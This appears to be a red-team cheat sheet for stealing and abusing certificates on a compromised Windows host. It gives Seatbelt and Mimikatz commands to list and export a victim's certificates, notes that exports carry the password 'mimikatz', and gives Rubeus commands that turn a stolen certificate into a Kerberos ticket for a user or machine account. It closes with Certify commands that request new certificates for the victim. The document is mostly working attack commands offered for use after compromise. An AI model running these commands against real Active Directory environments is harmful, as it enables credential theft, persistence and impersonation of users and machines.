* Scenario is you have compromised a user or computer

# Enumerate certificates the victim currently has

## Seatbelt

```
Seatbelt.exe certificates
```

## Mimikatz

```
mimikatz crypto::certificates
mimikatz crypto::certificates /systemstore:<name> /store:<name>
```

# Export their certificates

## Mimikatz

```
mimikatz crypto::certificates /export
mimikatz crypto::certificates /systemstore:<name> /store:<name> /export
mimikatz crypto::certificates /systemstore:local_machine /export
```

* When exporting with mimikatz the password will be `mimikatz`
* To extract a machine certificate local admin permissions are needed. 

# Use certificate to get a tgt

```
Rubeus.exe asktgt /user:<username> /certificate:<base64 of certificate> /password:<password> /nowrap
Rubeus.exe asktgt /user:<machine account>$ /enctype:aes256 /certificate:<base64 of certificate> /password:<password> /nowrap
```

# Request a certificate for the victim

```
Certify.exe request /ca:<certificate authority> /template:<template name>
Certify.exe request /ca:<certificate authority> /template:<template name> /machine
```

```